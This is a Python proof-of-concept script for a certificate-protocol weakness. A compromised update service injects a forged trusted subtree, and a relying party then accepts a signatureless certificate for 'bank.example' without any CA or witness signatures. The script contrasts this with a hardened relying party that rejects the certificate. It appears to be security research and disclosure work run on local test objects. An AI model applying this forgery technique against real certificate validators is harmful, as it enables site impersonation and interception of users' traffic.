#!/usr/bin/env python3
"""PoC 01: Unlogged Subtree Injection via Delegated Update Service (Section 7.4).

Demonstrates that an RP trusting an update service to pre-verify trusted subtrees
(Section 7.4 para 7) accepts a signatureless landmark-relative certificate for
`bank.example` with zero CA signatures, zero witness signatures, zero log entries,
and zero non-repudiable cryptographic evidence left on the victim RP.
"""

from __future__ import annotations

import sys

from der_x509 import LeafCertTemplate
from ed25519_pure import Ed25519KeyPair
from mtc09 import (
    CosignerKey,
    LocalCA,
    LocalRelyingParty,
    MTCLogEntry,
    MTCProof,
    TrustAnchorID,
    TrustedSubtree,
    hash_leaf,
)


def run() -> dict:
    now = 1_796_000_000
    ca_id = TrustAnchorID.parse("32473.1")
    w1_id = TrustAnchorID.parse("32473.201")

    ca_kp = Ed25519KeyPair.deterministic("poc01-ca")
    w1_kp = Ed25519KeyPair.deterministic("poc01-w1")
    attacker_leaf_kp = Ed25519KeyPair.deterministic("poc01-evil-leaf")

    honest_ca = LocalCA(ca_id, ca_kp)
    w1 = CosignerKey(w1_id, w1_kp, role="witness")

    # Victim RP relies on an application update service for trusted subtrees (Sec 7.4)
    victim_rp = LocalRelyingParty(
        ca_id=ca_id,
        ca_public_key=ca_kp.public_key,
        cosigners={w1.id_bytes: (w1_id, w1.public_key)},
        quorum_threshold=1,
    )

    # Compromised update service fabricates a 1-entry subtree [k, k+1) for bank.example
    # WITHOUT possessing the CA private key, witness private key, or logging anything.
    k = 4242
    evil_tpl = LeafCertTemplate(
        ca_id_bytes=ca_id.to_bytes(),
        subject_public_key_32=attacker_leaf_kp.public_key,
        dns_names=["bank.example"],
        not_before=now - 60,
        not_after=now + 7 * 86400,
    )
    evil_entry = MTCLogEntry.tbs_cert_entry(
        evil_tpl.encode_tbs_log_entry_contents(honest_ca.hash_fn)
    ).encode()
    forged_subtree_hash = hash_leaf(evil_entry)
    forged_subtree = TrustedSubtree(
        log_number=1, start=k, end=k + 1, subtree_hash=forged_subtree_hash
    )

    # Compromised update service pushes the forged trusted subtree to the victim RP
    victim_rp.install_trusted_subtrees_from_update_service([forged_subtree], landmark_num=99)

    # Attacker constructs signatureless landmark-relative cert (0 signatures, 0 proof hashes)
    serial = (1 << 48) | k
    proof = MTCProof.build(start=k, end=k + 1, inclusion_proof=[], signatures=[])
    forged_cert_der = evil_tpl.encode_x509_certificate(serial, proof.encode())

    # 1. Victim RP (trusting update service) ACCEPTS forged cert
    victim_res = victim_rp.verify_certificate(forged_cert_der, now=now)
    assert victim_res.ok and victim_res.mode == "landmark", f"Expected acceptance: {victim_res}"
    assert victim_res.dns_names == ["bank.example"]
    assert len(proof.signatures) == 0
    assert honest_ca.get_log(1).size == 0  # Honest CA log is completely empty

    # 2. Hardened RP (does NOT accept unverified trusted subtrees; requires cosignatures) REJECTS
    hardened_rp = LocalRelyingParty(
        ca_id=ca_id,
        ca_public_key=ca_kp.public_key,
        cosigners={w1.id_bytes: (w1_id, w1.public_key)},
        quorum_threshold=1,
    )
    hardened_res = hardened_rp.verify_certificate(forged_cert_der, now=now)
    assert not hardened_res.ok, "Hardened RP should reject signatureless unverified cert"

    return {
        "poc": "PoC 01: Delegated Update Service Subtree Injection",
        "forged_subtree": f"(log=1, [{k}, {k+1}), {forged_subtree_hash.hex()[:16]}..)",
        "cert_bytes": len(forged_cert_der),
        "cert_signatures": len(proof.signatures),
        "honest_ca_log_size": honest_ca.get_log(1).size,
        "victim_rp_accepts": victim_res.ok,
        "non_repudiable_ca_or_witness_sigs": 0,
        "hardened_rp_rejects": not hardened_res.ok,
    }


def main() -> int:
    res = run()
    print(f"[PASS] {res['poc']}")
    for k, v in res.items():
        if k != "poc":
            print(f"  {k}: {v}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
